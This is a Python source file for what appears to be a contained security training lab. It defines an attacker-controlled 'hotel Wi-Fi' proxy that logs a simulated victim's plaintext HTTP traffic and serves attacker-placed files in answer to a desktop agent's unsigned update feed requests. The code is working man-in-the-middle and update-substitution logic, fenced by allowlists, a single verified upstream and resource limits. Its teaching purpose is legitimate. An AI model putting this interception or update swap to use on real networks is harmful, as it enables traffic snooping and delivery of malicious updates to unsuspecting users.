"""The hotel Wi-Fi: the attacker's logging proxy for A02's cleartext-transport lesson.

Erik "works from the Fjallstuga hotel", whose Wi-Fi the attacker runs. The victim bot's browser is
pointed at this proxy (WIFI_BIND:3128), so every byte of Erik's browsing to the portal arrives on the
attacker's own `nordvik` interface and is relayed by this process, which appends it to the capture.
A real evil-twin hotspot routes packets instead of proxying them, and `tcpdump` on that interface
would show the same bytes; here the shell has no effective NET_RAW (containment), so the proxy is
the attacker's way to see them.

  GET|POST|HEAD http://<WIFI_UPSTREAM>[:80]/<path> HTTP/1.x   relayed to WIFI_UPSTREAM_IP:80, one
                     request per connection (`Connection: close`), the response relayed back
  CONNECT <WIFI_UPSTREAM>:443                                  answered `200 Connection Established`
                     and tunnelled as opaque bytes: the proxy never terminates TLS and has no
                     certificate or key, so the capture holds ciphertext only
  anything else      `403 Forbidden`, the connection closed, one line on stderr

The swap (A08's unsigned-update, R8): Erik's desktop agent (WIFI_AGENT, one of WIFI_CLIENTS) downloads its
update feed through the same Wi-Fi. A plain-HTTP GET from the agent whose absolute URL is exactly
  http://<WIFI_UPSTREAM>/v/unsigned-update/(vulnerable|naive|fixed)/downloads/(latest.json|nordvik-desktop-<x.y.z>.tar.gz)
is answered from <WIFI_SWAP>/<mode>/<file> when the attacker put one there (attacker/tools/wifi-swap.py): a regular
file, opened without following a symlink at any step under WIFI_SWAP, at most 1 MiB and written in the last 10
minutes. Anything else is relayed as before: other URLs, the victim's requests (also to the same path), HEAD and
POST, and CONNECT tunnels, which are never touched (no TLS is terminated). The agent holds at most 3 of the 8
connections, and its traffic goes to its own capture (/tmp/wifi/agent.log), never the victim's, so A02's lessons
see no heartbeat; each swap writes a line `swapped <url> (<n> bytes)` there. The agent's CONNECT tunnels are not
copied into it byte by byte: each gets its connection lines and `[<id>] tunnel closed (<n> bytes up, <m> down)`.

Containment (the attacker box is the only place this runs, and it is operator-controlled):
- Listens on one specific address (WIFI_BIND, no default, never a wildcard) and accepts connections
  from WIFI_CLIENTS only (the victim, 10.68.0.14); every other source is closed without a byte.
- Forwards only to WIFI_UPSTREAM ports 80 and 443, after resolving the name and checking that the
  answer is exactly WIFI_UPSTREAM_IP (then it connects to that address, not to the name).
- At most 8 connections at a time (the ninth is closed), 10 s without data closes a connection, a
  request head is at most 64 KiB and a request body at most 1 MiB, a connection lives 120 s at most.
- The capture (/tmp/wifi/capture.log) is capped at 4 MiB: past it, the file is cut to its last 1 MiB.
  It starts afresh when the victim opens its first connection after 30 s of quiet. The agent's capture
  (/tmp/wifi/agent.log) has the same rules, on its own.

The capture holds, per connection, a line `--- <time> <source> → <host>:<port> (HTTP)` or
`(CONNECT, encrypted)`, a line `[<id>] connection opened`, then the bytes in both directions as they
were relayed, as text, every line starting with the connection's short id and the direction
(`[3f2a] > ` from the victim, `[3f2a] < ` from the upstream), so connections that overlap stay
readable and a body can never start a line with "---" (a forged connection line). Control characters,
bidirectional marks and bytes that are not UTF-8 are shown as "." (a payload of the victim's must not
drive the presenter's terminal), and a carriage return that is not followed by a line feed as the
middle dot (it would overwrite the line).

Environment: WIFI_BIND and WIFI_CLIENTS (comma-separated) and WIFI_UPSTREAM / WIFI_UPSTREAM_IP are
required. WIFI_AGENT (optional) is the client whose feed can be swapped. WIFI_PORT (3128), WIFI_UPSTREAM_PORTS
("80,443"), WIFI_CAPTURE, WIFI_AGENT_CAPTURE and WIFI_SWAP are for tests only.
"""

import codecs
import ipaddress
import itertools
import os
import re
import select
import socket
import socketserver
import stat
import sys
import threading
import time
from datetime import datetime, timezone

DEFAULT_PORT = 3128
HTTP_PORT = 80
TLS_PORT = 443
MAX_CONNECTIONS = 8
IDLE_SECONDS = 10
MAX_LIFETIME = 120
HEAD_LIMIT = 64 * 1024
BODY_LIMIT = 1024 * 1024
CAPTURE = "/tmp/wifi/capture.log"
AGENT_CAPTURE = "/tmp/wifi/agent.log"
SWAP_DIR = "/tmp/wifi/swap"
SWAP_LIMIT = 1024 * 1024
SWAP_SECONDS = 10 * 60
# A swap file's time may be this far ahead of the clock (a copy on the same box is never further ahead).
SWAP_SKEW = 5
SWAP_MODES = ("vulnerable", "naive", "fixed")
AGENT_CONNECTIONS = 3
CAPTURE_CAP = 4 * 1024 * 1024
CAPTURE_KEEP = 1024 * 1024
QUIET_SECONDS = 30
CHUNK = 16 * 1024
# Control characters (tab, CR and LF kept), DEL, C1 controls, the Unicode line separators and the
# bidirectional marks, overrides and isolates: none reaches the capture as itself.
_HIDDEN = (list(range(0x00, 0x09)) + [0x0B, 0x0C] + list(range(0x0E, 0x20)) + list(range(0x7F, 0xA0))
           + [0x061C, 0x200E, 0x200F, 0x2028, 0x2029] + list(range(0x202A, 0x202F)) + list(range(0x2066, 0x206A)))
CONTROL = re.compile("[" + "".join("\\x%02x" % c if c < 0x100 else "\\u%04x" % c for c in _HIDDEN) + "]")
TOKEN = re.compile(r"[!#$%&'*+.^_`|~0-9A-Za-z-]+")
HEADER_VALUE = re.compile(r"[\t\x20-\x7e]*")
HOP_BY_HOP = {"connection", "proxy-connection", "proxy-authorization", "keep-alive", "te", "trailer", "upgrade", "expect", "host"}
FORBIDDEN = 403


def specific_address(name):
    value = os.environ.get(name, "")
    try:
        address = ipaddress.IPv4Address(value)
    except ValueError:
        sys.exit("wifi: %s must be a specific IPv4 address (got %r)" % (name, value))
    if address.is_unspecified:
        sys.exit("wifi: %s must be a specific IPv4 address (got %r)" % (name, value))
    return str(address)


def port_list(name, default):
    value = os.environ.get(name, default)
    if not re.fullmatch(r"[1-9][0-9]{0,4}(,[1-9][0-9]{0,4})*", value) or any(int(p) > 65535 for p in value.split(",")):
        sys.exit("wifi: %s must be a comma-separated list of ports (got %r)" % (name, value))
    return [int(p) for p in value.split(",")]


def config():
    """The settings from the environment: refuses to start without WIFI_BIND, WIFI_CLIENTS and the upstream."""
    cfg = {
        "bind": specific_address("WIFI_BIND"),
        "port": port_list("WIFI_PORT", str(DEFAULT_PORT))[0],
        "upstream_ip": specific_address("WIFI_UPSTREAM_IP"),
        "capture": os.environ.get("WIFI_CAPTURE", CAPTURE),
    }
    clients = [c.strip() for c in os.environ.get("WIFI_CLIENTS", "").split(",") if c.strip()]
    if not clients:
        sys.exit("wifi: WIFI_CLIENTS must name the allowed client addresses")
    for client in clients:
        try:
            if ipaddress.IPv4Address(client).is_unspecified:
                raise ValueError
        except ValueError:
            sys.exit("wifi: WIFI_CLIENTS holds a bad address %r" % client)
    cfg["clients"] = frozenset(clients)
    agent = os.environ.get("WIFI_AGENT", "")
    if agent and specific_address("WIFI_AGENT") not in cfg["clients"]:
        sys.exit("wifi: WIFI_AGENT %r must be one of WIFI_CLIENTS" % agent)
    cfg["agent"] = agent or None
    cfg["agent_capture"] = os.environ.get("WIFI_AGENT_CAPTURE", AGENT_CAPTURE)
    cfg["swap_dir"] = os.environ.get("WIFI_SWAP", SWAP_DIR)
    upstream = os.environ.get("WIFI_UPSTREAM", "").lower()
    if not re.fullmatch(r"[a-z0-9]([a-z0-9.-]{0,251}[a-z0-9])?", upstream):
        sys.exit("wifi: WIFI_UPSTREAM must be a host name (got %r)" % upstream)
    cfg["upstream"] = upstream
    ports = port_list("WIFI_UPSTREAM_PORTS", "%d,%d" % (HTTP_PORT, TLS_PORT))
    if len(ports) != 2:
        sys.exit("wifi: WIFI_UPSTREAM_PORTS must be the plain port and the TLS port")
    cfg["http_port"], cfg["tls_port"] = ports
    return cfg


def capture_path(cfg, src):
    """The capture a client's traffic goes to: the agent's own, or the victim's (A02's)."""
    return cfg["agent_capture"] if src == cfg["agent"] else cfg["capture"]


def swap_target(cfg, src, method, target):
    """(mode, file) when this request may be answered from a swap file: a GET from the agent for exactly one of the
    six feed URLs; else None."""
    if cfg["agent"] is None or src != cfg["agent"] or method != "GET":
        return None
    m = re.fullmatch(r"http://%s/v/unsigned-update/(%s)/downloads/(latest\.json|nordvik-desktop-[0-9]{1,4}\.[0-9]{1,4}\.[0-9]{1,4}\.tar\.gz)"
                     % (re.escape(cfg["upstream"]), "|".join(SWAP_MODES)), target)
    return (m.group(1), m.group(2)) if m else None


def read_swap(root, mode, name):
    """The swap file's bytes, or None: each step under `root` (the root too) is opened without following a symlink,
    and the file must be a regular file of at most SWAP_LIMIT bytes, written in the last SWAP_SECONDS."""
    flags = os.O_RDONLY | os.O_NOFOLLOW | os.O_NONBLOCK | os.O_CLOEXEC
    fds = []
    try:
        fds.append(os.open(root, flags | os.O_DIRECTORY))
        fds.append(os.open(mode, flags | os.O_DIRECTORY, dir_fd=fds[0]))
        fds.append(os.open(name, flags, dir_fd=fds[1]))
        info = os.fstat(fds[2])
        age = time.time() - info.st_mtime
        if not stat.S_ISREG(info.st_mode) or info.st_size > SWAP_LIMIT or not -SWAP_SKEW <= age < SWAP_SECONDS:
            return None
        data = b""
        while len(data) <= SWAP_LIMIT:
            chunk = os.read(fds[2], CHUNK)
            if not chunk:
                return data
            data += chunk
        return None  # it grew past the limit while being read
    except OSError:
        return None
    finally:
        for fd in fds:
            os.close(fd)


class Capture:
    """The capture file: appended to under a lock, opened for each write so that `: > capture.log` empties it.

    Every line is written whole: a connection line (`---`) or a line of relayed text with its prefix.
    When one stream's line is unfinished and another writes, a line feed goes in first."""

    def __init__(self, path):
        self.path = path
        self.lock = threading.Lock()
        self.last_activity = float("-inf")
        self.at_line_start = True
        self.owner = None
        self.ids = itertools.count(1)
        os.makedirs(os.path.dirname(path), mode=0o700, exist_ok=True)

    def new_id(self):
        with self.lock:
            return "%04x" % (next(self.ids) & 0xFFFF)

    def touch(self, fresh):
        """Note activity; when `fresh` (a victim connection) and the last one is over QUIET_SECONDS ago,
        start the file over."""
        with self.lock:
            now = time.monotonic()
            if fresh and now - self.last_activity > QUIET_SECONDS:
                open(self.path, "wb").close()
                self.at_line_start = True
                self.owner = None
            self.last_activity = now

    def write(self, owner, prefix, text):
        """Append `text` for the stream `owner`, `prefix` at the start of each of its lines."""
        with self.lock:
            out = []
            for segment in re.findall(r"[^\n]*\n|[^\n]+", text):
                if not self.at_line_start and self.owner != owner:
                    out.append("\n")
                    self.at_line_start = True
                if self.at_line_start:
                    out.append(prefix)
                out.append(segment)
                self.at_line_start = segment.endswith("\n")
                self.owner = owner
            if not out:
                return
            with open(self.path, "ab") as f:
                f.write("".join(out).encode("utf-8"))
                size = f.tell()
            if size > CAPTURE_CAP:
                with open(self.path, "r+b") as f:
                    f.seek(-CAPTURE_KEEP, os.SEEK_END)
                    keep = f.read()
                    f.seek(0)
                    f.write(keep)
                    f.truncate()
            self.last_activity = time.monotonic()


class Stream:
    """One direction of one connection, as capture text: UTF-8 (invalid bytes as "."), hidden characters
    as ".", a carriage return not followed by a line feed as the middle dot (held back until the next
    byte says which), every line prefixed with the connection's id and the direction."""

    def __init__(self, capture, owner, prefix):
        self.capture = capture
        self.owner = owner
        self.prefix = prefix
        self.decoder = codecs.getincrementaldecoder("utf-8")("replace")
        self.held_cr = False

    def feed(self, data, final=False):
        text = self.decoder.decode(data, final)
        if self.held_cr:
            text = "\r" + text
            self.held_cr = False
        if text.endswith("\r") and not final:
            text, self.held_cr = text[:-1], True
        text = re.sub(r"\r(?!\n)", "\u00b7", text)
        self.capture.write(self.owner, self.prefix, CONTROL.sub(".", text.replace("\ufffd", ".")))


class Refuse(Exception):
    """A request the proxy does not relay."""


class Wifi(socketserver.ThreadingTCPServer):
    allow_reuse_address = True
    daemon_threads = True
    request_queue_size = 8

    def __init__(self, cfg):
        self.cfg = cfg
        # One capture per file: the victim's (A02) and the agent's (A08), never mixed.
        self.captures = {path: Capture(path) for path in {cfg["capture"], cfg["agent_capture"]}}
        self.slots = threading.BoundedSemaphore(MAX_CONNECTIONS)
        self.agent_slots = threading.BoundedSemaphore(AGENT_CONNECTIONS)
        super().__init__((cfg["bind"], cfg["port"]), Handler)


def sanitize(text, limit=200):
    return CONTROL.sub(".", text)[:limit].replace("\r", ".").replace("\n", ".")


class Handler(socketserver.BaseRequestHandler):
    def setup(self):
        self.cfg = self.server.cfg
        self.src = self.client_address[0]
        self.capture = self.server.captures[capture_path(self.cfg, self.src)]
        self.deadline = time.monotonic() + MAX_LIFETIME
        self.counted = False
        self.agent_counted = False
        self.streams = []

    def handle(self):
        if self.src not in self.cfg["clients"]:
            return  # closed without a byte; not counted, not logged as the victim
        if self.src == self.cfg["agent"]:
            if not self.server.agent_slots.acquire(blocking=False):
                return  # the agent holds at most AGENT_CONNECTIONS of the MAX_CONNECTIONS
            self.agent_counted = True
        if not self.server.slots.acquire(blocking=False):
            return
        self.counted = True
        self.capture.touch(True)
        self.request.settimeout(IDLE_SECONDS)
        try:
            self.serve()
        except Refuse as why:
            self.refuse(str(why))
        except (OSError, ValueError):
            pass
        finally:
            for stream in self.streams:
                stream.feed(b"", final=True)

    def finish(self):
        if self.counted:
            self.server.slots.release()
        if self.agent_counted:
            self.server.agent_slots.release()

    # --- reading the request --------------------------------------------------------------------

    def remaining(self):
        left = self.deadline - time.monotonic()
        if left <= 0:
            raise TimeoutError
        return min(IDLE_SECONDS, left)

    def recv(self, sock, size=CHUNK):
        sock.settimeout(self.remaining())
        return sock.recv(size)

    def read_head(self):
        """The request head (up to the blank line) and any bytes already read past it."""
        data = b""
        started = time.monotonic()
        while b"\r\n\r\n" not in data:
            if re.search(rb"(?<!\r)\n", data):
                raise Refuse("a bare line feed in the request head")
            if len(data) > HEAD_LIMIT or time.monotonic() - started > IDLE_SECONDS:
                raise Refuse("request head too large or too slow")
            chunk = self.recv(self.request)
            if not chunk:
                raise Refuse("closed before the request was complete")
            data += chunk
        head, _, rest = data.partition(b"\r\n\r\n")
        if re.search(rb"(?<!\r)\n", head):
            raise Refuse("a bare line feed in the request head")
        if len(head) > HEAD_LIMIT:
            raise Refuse("request head too large")
        return head, rest, data[:len(head) + 4]

    def refuse(self, why):
        sys.stderr.write("wifi: refused %s: %s\n" % (self.src, sanitize(why)))
        try:
            self.request.sendall(b"HTTP/1.1 403 Forbidden\r\nContent-Length: 0\r\nConnection: close\r\n\r\n")
        except OSError:
            pass

    def serve(self):
        head, rest, raw = self.read_head()
        try:
            text = head.decode("ascii")
        except UnicodeDecodeError:
            raise Refuse("request head is not ASCII")
        lines = text.split("\r\n")
        m = re.fullmatch(r"([A-Z]+) (\S+) HTTP/1\.[01]", lines[0])
        if not m:
            raise Refuse("bad request line %r" % lines[0][:80])
        method, target = m.group(1), m.group(2)
        if method == "CONNECT":
            return self.tunnel(target, raw, rest)
        if method in ("GET", "POST", "HEAD"):
            return self.relay(method, target, lines[1:], raw, rest)
        raise Refuse("method %s" % method)

    # --- the upstream ---------------------------------------------------------------------------

    def connect_upstream(self, port):
        """A connection to the upstream address, after the name resolved to exactly that address."""
        try:
            answers = {a[4][0] for a in socket.getaddrinfo(self.cfg["upstream"], port, socket.AF_INET, socket.SOCK_STREAM)}
        except OSError:
            answers = set()
        if answers != {self.cfg["upstream_ip"]}:
            sys.stderr.write("wifi: %s resolves to %s, not %s\n" % (self.cfg["upstream"], sorted(answers), self.cfg["upstream_ip"]))
            raise Refuse("upstream not found")
        up = socket.create_connection((self.cfg["upstream_ip"], port), timeout=5)
        up.settimeout(IDLE_SECONDS)
        return up

    def open_capture(self, kind):
        """The connection's line and its streams; called once the upstream is reached."""
        cid = self.capture.new_id()
        self.client_stream = Stream(self.capture, (cid, "c"), "[%s] > " % cid)
        self.upstream_stream = Stream(self.capture, (cid, "u"), "[%s] < " % cid)
        self.streams = [self.client_stream, self.upstream_stream]
        self.capture.write(None, "", self.header(kind))
        self.capture.write(None, "", "[%s] connection opened\n" % cid)

    def header(self, kind):
        stamp = datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")
        port = self.cfg["http_port"] if kind == "HTTP" else self.cfg["tls_port"]
        suffix = "HTTP" if kind == "HTTP" else "CONNECT, encrypted"
        return "--- %s %s → %s:%d (%s)\n" % (stamp, self.src, self.cfg["upstream"], port, suffix)

    def log_client(self, data):
        self.client_stream.feed(data)

    def log_upstream(self, data):
        self.upstream_stream.feed(data)

    # --- plain HTTP -----------------------------------------------------------------------------

    def relay(self, method, target, header_lines, raw, rest):
        m = re.fullmatch(r"http://([A-Za-z0-9.-]{1,253})(?::([0-9]{1,5}))?(/[\x21-\x7e]*)", target)
        if not m or m.group(1).lower() != self.cfg["upstream"]:
            raise Refuse("%s %s is not for %s" % (method, target[:80], self.cfg["upstream"]))
        if m.group(2) not in (None, str(self.cfg["http_port"])) or "#" in m.group(3):
            raise Refuse("port or fragment in %s" % target[:80])
        path = m.group(3)
        authority = self.cfg["upstream"] + ("" if m.group(2) is None else ":" + m.group(2))
        headers = []
        length = None
        for line in header_lines:
            if not line:
                continue
            name, sep, value = line.partition(":")
            if not sep or not TOKEN.fullmatch(name) or not HEADER_VALUE.fullmatch(value):
                raise Refuse("bad header line %r" % line[:60])
            lower = name.lower()
            if lower == "transfer-encoding":
                raise Refuse("transfer-encoding")
            if lower == "content-length":
                if length is not None or not re.fullmatch(r"[0-9]{1,8}", value.strip()):
                    raise Refuse("bad content-length")
                length = int(value.strip())
            if lower not in HOP_BY_HOP:
                headers.append("%s:%s" % (name, value))
        if length is not None and length > BODY_LIMIT:
            raise Refuse("request body too large")
        if method != "POST" and length:
            raise Refuse("a body on %s" % method)
        swap = swap_target(self.cfg, self.src, method, target)
        data = read_swap(self.cfg["swap_dir"], *swap) if swap else None
        if data is not None:
            return self.answer_swap(target, swap[1], raw, data)
        up = self.connect_upstream(self.cfg["http_port"])
        with up:
            self.open_capture("HTTP")
            self.log_client(raw)
            # One request: the head ends at the blank line, even when no header is left after the drops.
            head = "\r\n".join(["%s %s HTTP/1.1" % (method, path), "Host: %s" % authority, *headers, "Connection: close", "", ""])
            up.sendall(head.encode("ascii") + rest[:length or 0])
            sent = min(len(rest), length or 0)
            if sent:
                self.log_client(rest[:sent])
            while sent < (length or 0):
                chunk = self.recv(self.request, min(CHUNK, length - sent))
                if not chunk:
                    raise Refuse("closed in the middle of a body")
                sent += len(chunk)
                up.sendall(chunk)
                self.log_client(chunk)
            while True:
                data = self.recv(up)
                if not data:
                    break
                self.request.sendall(data)
                self.log_upstream(data)

    def answer_swap(self, url, name, raw, data):
        """The agent's feed GET answered with the attacker's file, as the portal would answer it; the upstream never
        sees the request."""
        self.open_capture("HTTP")
        self.log_client(raw)
        self.capture.write(None, "", "swapped %s (%d bytes)\n" % (url, len(data)))
        kind = "application/json; charset=utf-8" if name == "latest.json" else "application/gzip"
        head = "HTTP/1.1 200 OK\r\nContent-Type: %s\r\nContent-Length: %d\r\nConnection: close\r\n\r\n" % (kind, len(data))
        self.request.sendall(head.encode("ascii") + data)

    # --- CONNECT ---------------------------------------------------------------------------------

    def tunnel(self, target, raw, rest):
        m = re.fullmatch(r"([A-Za-z0-9.-]{1,253}):([0-9]{1,5})", target)
        if not m or m.group(1).lower() != self.cfg["upstream"] or m.group(2) != str(self.cfg["tls_port"]):
            raise Refuse("CONNECT %s is not %s:%d" % (target[:80], self.cfg["upstream"], self.cfg["tls_port"]))
        up = self.connect_upstream(self.cfg["tls_port"])
        # The agent's tunnels (a heartbeat every 3 s) are ciphertext nobody reads: its capture gets the connection's
        # lines and one closing line with the byte counts, never the bytes, so agent.log stays small.
        quiet = self.src == self.cfg["agent"]
        counts = {"up": 0, "down": 0}

        def counter(direction, log):
            def note(data):
                counts[direction] += len(data)
                if not quiet:
                    log(data)
            return note

        with up:
            self.open_capture("CONNECT")
            cid = self.client_stream.owner[0]
            log_up, log_down = counter("up", self.log_client), counter("down", self.log_upstream)
            try:
                self.request.sendall(b"HTTP/1.1 200 Connection Established\r\n\r\n")
                if rest:
                    up.sendall(rest)
                    log_up(rest)
                sides = {self.request: (up, log_up), up: (self.request, log_down)}
                while True:
                    ready, _, _ = select.select(list(sides), [], [], self.remaining())
                    if not ready:
                        return  # nothing for IDLE_SECONDS
                    for source in ready:
                        data = source.recv(CHUNK)
                        if not data:
                            return
                        other, log = sides[source]
                        other.sendall(data)
                        log(data)
            finally:
                if quiet:
                    self.capture.write(None, "", "[%s] tunnel closed (%d bytes up, %d down)\n" % (cid, counts["up"], counts["down"]))


def main():
    cfg = config()
    server = Wifi(cfg)
    sys.stderr.write("wifi: listening on %s:%d for %s, relaying %s only\n" % (
        cfg["bind"], cfg["port"], ",".join(sorted(cfg["clients"])), cfg["upstream"]))
    server.serve_forever()


if __name__ == "__main__":
    main()
